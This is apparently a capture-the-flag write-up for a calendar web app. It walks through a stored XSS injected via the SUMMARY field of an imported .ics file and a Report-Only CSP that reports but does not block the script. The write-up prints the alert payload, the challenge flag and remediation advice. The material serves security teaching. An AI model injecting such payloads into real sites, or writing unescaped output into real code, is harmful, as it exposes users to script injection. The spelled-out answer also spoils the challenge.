
# Iced — Writeup

**Category:** Web  
**Difficulty:** Medium  
**Vulnerability:** Stored Cross-Site Scripting (XSS) via iCalendar Import  
**Flag:** `WEBVERSE{2c45ee64681f59cc41db5994d2c49174}`

## 1. Overview

Iced is a calendar application that supports importing events through iCalendar (`.ics`) files.

The application stores imported event titles and later renders them on the calendar page. However, event titles are inserted into the HTML without proper escaping.

This creates a **Stored Cross-Site Scripting (XSS)** vulnerability: an attacker can place JavaScript inside an event's `SUMMARY` field, import the calendar, and execute the payload whenever the calendar page is viewed.

The challenge has an additional detection mechanism. The calendar sends a `Content-Security-Policy-Report-Only` header. Inline scripts are not blocked, but the browser reports CSP violations to the server. The application uses a received violation report as proof of execution and unlocks the flag.

**Vulnerability Chain:**

1. Import a malicious `.ics` event.
2. Inject HTML/JavaScript through the `SUMMARY` field.
3. Open the calendar page and trigger stored XSS.
4. The browser reports the inline-script CSP violation.
5. The server marks the session as solved.
6. Retrieve the flag through `/__status.php`.

## 2. Reconnaissance

The homepage provides two ways to import calendar events:

- Upload an `.ics` file.
- Paste iCalendar content directly into the import form.

Both methods submit data to:

```text
/import.php
```

A normal calendar event can be imported using:

```ics
BEGIN:VCALENDAR
VERSION:2.0
PRODID:-//Test//EN
BEGIN:VEVENT
UID:normal-event-1
DTSTART:20260911T100000
DTEND:20260911T110000
SUMMARY:HelloWorld123
END:VEVENT
END:VCALENDAR
```

After importing, the event appears on:

```text
/calendar.php
```

The rendered HTML contains:

```html
<div class="event">HelloWorld123</div>
```

### Testing HTML escaping

To determine whether the event title was properly escaped, I imported an event with this title:

```ics
SUMMARY:<b>Bold123</b>
```

The calendar rendered:

```html
<div class="event"><b>Bold123</b></div>
```

The HTML tags were preserved instead of being displayed as plain text.

This confirmed that the application was inserting the imported event title directly into the page without HTML escaping.

## 3. Vulnerability Analysis

### Stored XSS in the SUMMARY field

The vulnerable rendering behavior in `calendar.php` is equivalent to:

```php
<div class="event"><?= $summary ?></div>
```

The application does not apply `htmlspecialchars()` or another appropriate output-encoding function before rendering the imported title.

As a result, an attacker-controlled `SUMMARY` value becomes active HTML.

For example:

```ics
SUMMARY:<script>alert('xss-ics')</script>
```

When the calendar page renders this event, the browser interprets the script tag as executable JavaScript.

Because the payload is stored during import, it executes again whenever the affected calendar is loaded.

## 4. Exploitation

### Step 1 — Craft a malicious iCalendar event

Create a minimal `.ics` payload:

```ics
BEGIN:VCALENDAR
VERSION:2.0
PRODID:-//Test//EN
BEGIN:VEVENT
UID:xss-ics-1
DTSTART:20260911T100000
DTEND:20260911T110000
SUMMARY:<script>alert('xss-ics')</script>
END:VEVENT
END:VCALENDAR
```

The malicious JavaScript is placed directly inside the event's `SUMMARY` field.

### Step 2 — Import the payload

1. Open the challenge homepage.
2. Expand **Or paste iCalendar text**, or upload the `.ics` file.
3. Paste the malicious calendar content.
4. Submit the import form.

The application processes the event and redirects to:

```text
/calendar.php
```

### Step 3 — Confirm JavaScript execution

The imported event is rendered on the September 2026 calendar.

When the page loads, the browser executes:

```javascript
alert('xss-ics');
```

The alert appears immediately.

The behavior was also verified using headless Chromium, confirming that the script executes in the calendar application's origin.

## 5. CSP Report-Only Analysis

The challenge uses an additional mechanism to detect successful script execution.

The calendar response includes:

```http
Content-Security-Policy-Report-Only: default-src 'self'; script-src 'self'; style-src 'self'; font-src 'self'; img-src 'self' data:; base-uri 'none'; form-action 'self'; report-uri /__csp-report.php
```

The important distinction is that this is a **Report-Only** policy.

Unlike an enforcing Content Security Policy, it does not block scripts that violate the policy. Instead, it records the violation and reports it to the configured endpoint.

### What happens when the payload executes?

The inline script violates:

```text
script-src 'self'
```

The browser logs a CSP violation similar to:

```text
Executing inline script violates the following Content Security Policy directive:
"script-src 'self'".

The policy is report-only, so the violation has been logged
but no further action has been taken.
```

Despite the violation, the script still executes.

The browser then sends a CSP violation report to:

```text
/__csp-report.php
```

### The report endpoint

The application accepts CSP report JSON containing fields such as:

```json
{
  "csp-report": {
    "violated-directive": "script-src",
    "effective-directive": "script-src",
    "blocked-uri": "inline"
  }
}
```

Testing confirmed that the endpoint uses the received report to mark the associated session as solved.

The session is tracked using the `ic_sid` cookie.

Therefore, the intended challenge flow is:

1. The stored XSS executes.
2. The browser detects the inline-script policy violation.
3. The browser submits a CSP report.
4. The backend processes the report and marks the session as solved.

**Important:** A CSP report is not cryptographic proof that JavaScript executed. The application trusts the submitted violation report as its solve condition.

## 6. Retrieving the Flag

The frontend contains a polling script:

```text
/static/js/poll.js
```

It periodically requests:

```text
/__status.php
```

The polling interval is approximately two seconds.

When the backend marks the session as solved, the status endpoint returns:

```json
{
  "solved": true,
  "flag": "WEBVERSE{2c45ee64681f59cc41db5994d2c49174}"
}
```

The calendar page then unhides the `#wv-solve` banner and displays the unlocked account key.

The flag is:

```text
WEBVERSE{2c45ee64681f59cc41db5994d2c49174}
```

## 7. Root Cause

The challenge combines two security weaknesses:

1. **Stored XSS:** Imported iCalendar event titles are rendered without HTML escaping.
2. **Report-Only CSP:** The policy reports inline-script violations but does not prevent execution.

The backend also trusts client-submitted CSP reports as evidence that the challenge condition has been met.

## 8. Remediation

### 1. Escape event titles

Treat imported iCalendar values as untrusted text.

In PHP:

```php
echo htmlspecialchars(
    $summary,
    ENT_QUOTES | ENT_SUBSTITUTE,
    'UTF-8'
);
```

This ensures that HTML markup inside an event title is displayed as text rather than interpreted by the browser.

### 2. Enforce Content Security Policy

Use an enforcing CSP header instead of Report-Only:

```http
Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'none'; form-action 'self'
```

Avoid `unsafe-inline` for scripts. If inline scripts are required, use nonces or hashes.

### 3. Parse iCalendar data safely

Follow RFC 5545 when parsing imported calendar files:

- Handle escaped commas, semicolons, and newline sequences.
- Handle folded iCalendar lines.
- Validate event properties.
- Convert parsed values into plain-text data before rendering.

### 4. Do not trust CSP reports as proof of execution

CSP reports are useful for monitoring and debugging, but they are client-generated and should not be treated as trustworthy authorization or verification signals.

## 9. Key Takeaways

- Imported calendar files are untrusted input.
- iCalendar `SUMMARY` values can become an XSS injection point.
- Stored XSS executes when another user or the same user views the affected page.
- CSP Report-Only monitors violations without blocking the corresponding scripts.
- Client-submitted CSP reports should never be treated as reliable proof of JavaScript execution.

## 10. Flag

```text
WEBVERSE{2c45ee64681f59cc41db5994d2c49174}
```
